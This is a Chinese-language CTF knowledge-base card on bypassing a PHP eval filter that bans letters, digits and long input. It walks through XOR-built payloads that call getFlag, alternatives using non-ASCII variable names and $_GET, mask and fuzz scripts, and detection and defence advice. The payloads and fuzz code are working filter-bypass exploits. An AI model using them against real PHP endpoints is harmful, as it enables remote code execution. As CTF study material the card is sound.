---
id: web-php-rce-eval-no-alnum-brace-xor-getflag-length-limit
title: eval 无字母数字 + strlen≤40/50：用 { 与控制字节异或拼出 getFlag 并变量函数调用（28 字节）；下划线也被滤时改用中文或 %7f–%8c 高字节变量名
type: scenario
domain: web
path: web/php/rce
technique: php-eval-no-alnum-brace-xor-function-name-length-limit
tags:
- php
- rce
- eval
- no-alnum
- xor
- waf-bypass
- length-limit
- variable-function
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1442
  verified_at: '2026-12-20T22:34:29+08:00'
  notes: 已对照原文与截图核对：strlen>40/50、[A-Za-z0-9]+ 与 [A-Za-z0-9_]+、@eval、hint getFlag；{ 0x7b ^ 0x1c/0x1e/0x0f/0x3d/0x17/0x1a 得 getFlag（28 字节）、fuzz 表 15/23/26/28/30/61、%7f–%8c 变量名可用、37 字节 _GET 写法均与原文一致；本卡无 cve 字段（已 validate 通过），无 affected_versions。
url: /docs/web/php/rce/web-php-rce-eval-no-alnum-brace-xor-getflag-length-limit/
draft: false
kb_aliases:
- '{{{{ 异或 getFlag'
- 28 字节 无字母数字 payload
- eval 长度限制 异或 函数名
- 中文变量名 绕 下划线过滤
- '%7f 变量名'
- 无字母数字 变量函数 调用
- 单字符掩码 异或 整串
---

## 一句话结论

`code` 参数先过 `strlen($code)>40` 与 `preg_match("/[A-Za-z0-9]+/", $code)` 再 `@eval($code)`，hint 告知存在 `getFlag()` 函数。用 PHP 字符串异或：`$_="{{{{{{{"^"%1c%1e%0f%3d%17%1a%1c";$_();`——7 个 `{`（0x7b）与 URL 解码出的 7 个控制字节逐字节异或得到 `getFlag`，赋给 `$_` 后 `$_()` 变量函数调用；URL 解码后 28 字节 ≤ 40、字面不含任何字母数字。第二题长度放宽到 50 但连 `_` 也滤（`/[A-Za-z0-9_]+/`）：把变量名 `$_` 换成中文 `$哼`，或用 fuzz 出的 `%7f`–`%8c` 中任一高字节字符作变量名即可。

## 原理

- 题面（原文第 1 题代码，图 23）：

```php
<?php
include'flag.php';
if(isset($_GET['code'])){
    $code=$_GET['code'];
    if(strlen($code)>40){
        die("Long.");
    }
    if(preg_match("/[A-Za-z0-9]+/",$code)){
        die("NO.");
    }
    @eval($code);
}else{
    highlight_file(__FILE__);
}
//$hint = "php function getFlag() to get flag";
?>
```

  第 2 题（图 27）只改两处：`strlen($code)>50` → `die("Too Long.")`；`preg_match("/[A-Za-z0-9_]+/",$code)` → `die("Not Allowed.")`。

- **字符串异或**：PHP 的 `^` 对两个字符串逐字节异或。取 `{`（0x7b）作单字节掩码：
  - 0x7b ^ 0x1c = 0x67 `'g'`
  - 0x7b ^ 0x1e = 0x65 `'e'`
  - 0x7b ^ 0x0f = 0x74 `'t'`
  - 0x7b ^ 0x3d = 0x46 `'F'`
  - 0x7b ^ 0x17 = 0x6c `'l'`
  - 0x7b ^ 0x1a = 0x61 `'a'`
  - 0x7b ^ 0x1c = 0x67 `'g'`

  于是 `"{{{{{{{" ^ "%1c%1e%0f%3d%17%1a%1c"` == `"getFlag"`（`%1c` 等由 HTTP 层 URL 解码成单字节，PHP 收到的字面量里就是这些控制字符）。
- **过黑名单**：`%`、`{`、`}`、`^`、`"`、`$`、`;`、`(`、`)` 与 0x0f–0x3d 的控制字节都不在 `[A-Za-z0-9]` 里；eval 执行时异或产物是运行时才出现的字符串 `getFlag`。
- **为什么 28 字节这么短**：经典写法是逐字符 `('%XX'^'`')` 再拼接，本写法把 7 个掩码并成一个 `"{{{{{{{"`（省掉重复引号/括号/点号），控制字节并成一个 `"%1c…"`，一次 `^` 得整串；`$_="…";$_();` 共 28 字节（`strlen($code)<=40` 内）。
- **变量函数调用**：`$_` 的值是字符串 `getFlag`，`$_()` 即调用 `getFlag()`（`$_` 是合法变量名，第 1 题 `_` 未被禁）。
- **第 2 题下划线过滤**：`_` 落在 `[A-Za-z0-9_]` 里，`$_` 直接命中黑名单。PHP 变量名允许非 ASCII 字节：换成中文 `$哼`，或 `%7f`–`%8c` 任一高字节（原文 fuzz 实测 14 个值可用），其余构造一字不改：`$哼="{{{{{{{"^"%1c%1e%0f%3d%17%1a%1c";$哼();`。
- **另一条 37 字节写法**（第 1 题）：`$_="`{{{"^"?<>/";${$_}[_](${$_}[__]);` 加独立 GET 参数 `_=getFlag`——`"`{{{" ^ "?<>/"` 得 `_GET`（0x60^0x3f=`_`、0x7b^0x3c=`G`、0x7b^0x3e=`E`、0x7b^0x2f=`T`），`${$_}[_]` 即 `$_GET['_']`（值 `getFlag`），`{$_}[__]` 即 `$_GET['__']`（未设 → null），于是 `getFlag(null)`。该写法含 `_`，只适用于第 1 题。

## 触发条件

- `eval($code)` / `assert($code)` 直接执行请求参数，前面是「禁字母数字（可能含下划线）+ 长度上限」的黑名单；
- 存在一个已可调用、无参（或可带 null）的目标函数（hint 的 `getFlag()`）；
- 过滤在 URL 解码之后的 PHP 字符串上生效（`%XX` 解码出的控制字节不含字母数字）；
- 第 2 题：PHP 接受非 ASCII 字节作变量名（原文环境 fuzz 实测 `%7f`–`%8c` 可用）。

## 利用步骤

1. 读题面：`strlen` 上限、黑名单是否含 `_`、hint 的函数名。
2. 选掩码 `{`（0x7b），对目标函数名逐字符求 `0x7b ^ ord(ch)` 得控制字节（fuzz 脚本见下）。
3. 组合 payload：`$_="{{{{{{{"^"%1c%1e%0f%3d%17%1a%1c";$_();`（28 字节，`%XX` 在 URL 里保持百分号形式）。
4. 以 `?code=` 提交（整个 payload URL 编码）。
5. 页面回显 flag。
6. 第 2 题：变量名位改 `$哼` 或 `%7f`–`%8c` 中任一字节。
7. 或第 1 题用 37 字节的 `$_GET[_]` 写法。

## PoC

```text
GET /index.php?code=$_="{{{{{{{"^"%1c%1e%0f%3d%17%1a%1c";$_(); HTTP/1.1
```

（`$`、`{`、`"`、`^`、`;`、`(`、`)` 可按需 URL 编码；`%1c` 等必须以 `%XX` 形式让 Web 层解码成单字节。）

```php
// 生成掩码表：枚举 i 使 { ^ chr(i) 命中目标字符
$a = str_split('getFlag');
for ($i = 0; $i < 256; $i++) {
    $ch = '{' ^ chr($i);
    if (in_array($ch, $a, true)) echo "{ ^ chr($i) = $ch\n";
}
// 输出：15→t，23→l，26→a，28→g，30→e，61→F
echo "{{{{{{{" ^ chr(28).chr(30).chr(15).chr(61).chr(23).chr(26).chr(28); // getFlag
```

第 2 题（下划线被滤）：

```text
?code=$哼="{{{{{{{"^"%1c%1e%0f%3d%17%1a%1c";$哼();
```

```python
# 原文思路：把变量名位换成 %00–%ff，看响应里是否出现 flag
import requests
for i in range(0, 256):
    asc = "%%%02x" % i
    url = 'http://localhost/index2.php?code=$%s="{{{{{{{"^"%%1c%%1e%%0f%%3d%%17%%1a%%1c";$%s();' % (asc, asc)
    if 'flag' in requests.get(url).text.lower():
        print(asc + " 可用")
# 原文环境可用：%7f %80 %81 %82 %83 %84 %85 %86 %87 %88 %89 %8a %8b %8c
```

37 字节的 `_GET` 写法（第 1 题）：

```text
?code=$_="`{{{"^"?<>/";${$_}[_](${$_}[__]);&_=getFlag
```

## 变体与关联

- [[web-php-rce-no-alnum-xor-encoded-string-construction]]：无字母数字异或构造通用卡（逐字符 `('%XX'^'`')` 拼 assert/_POST）；本卡是「长度受限下用单字符 `{` 整串异或拼既定函数名 + 变量函数调用」，并带 `_` 被滤后的非 ASCII 变量名变体。
- [[web-php-rce-no-alnum-variable-variable-xor-short-webshell]]：18 字节 `${高字节^0xff}{下标}()` 变体（不依赖既定函数名，取 `$_GET` 下标当函数名）。
- [[web-php-rce-webshell-invisible-char-variable-name-regex-bypass]]：0x7F 变量名绕过正则查杀（同族不可见字节变量名）。
- [[web-php-rce-eval-no-alnum-shorttag-backtick-glob-cat-read-file]]：同题另一思路——短标签 + 反引号 + glob 通配（`/???/??? /????` → `/bin/cat /FLAG`，依赖 short_open_tag）。
- [[web-php-rce-no-alnum-nan-inf-length-compression]]：无字母数字 payload 的长度压缩。
- 变体：掩码可换 `~`、`]`、`@` 等非字母数字字符，控制字节随之变；变量名可用中文或高字节；`$_GET[_]` 写法；`getFlag(null)` 调用形式。
- 边界：PHP 7/8 仍支持 eval 内的变量函数调用；若黑名单还禁 `^`、`{`、`$`，或对解码后原始字节做白名单，则需另寻构造。

## 检测与防御

- 检测：请求参数中出现 `%00`–`%1f`、`%7f`–`%8c` 编码或原始控制/高字节、`^` 异或表达式、非 ASCII 变量名；eval 前只做「禁字母数字」的字符黑名单本身就是缺陷。
- 防御：不要对用户输入 `eval`；必须求值时用白名单解析器；`disable_functions` 禁 eval/assert；过滤在 URL 解码后按字节白名单（如 `[a-z0-9_]`）执行。
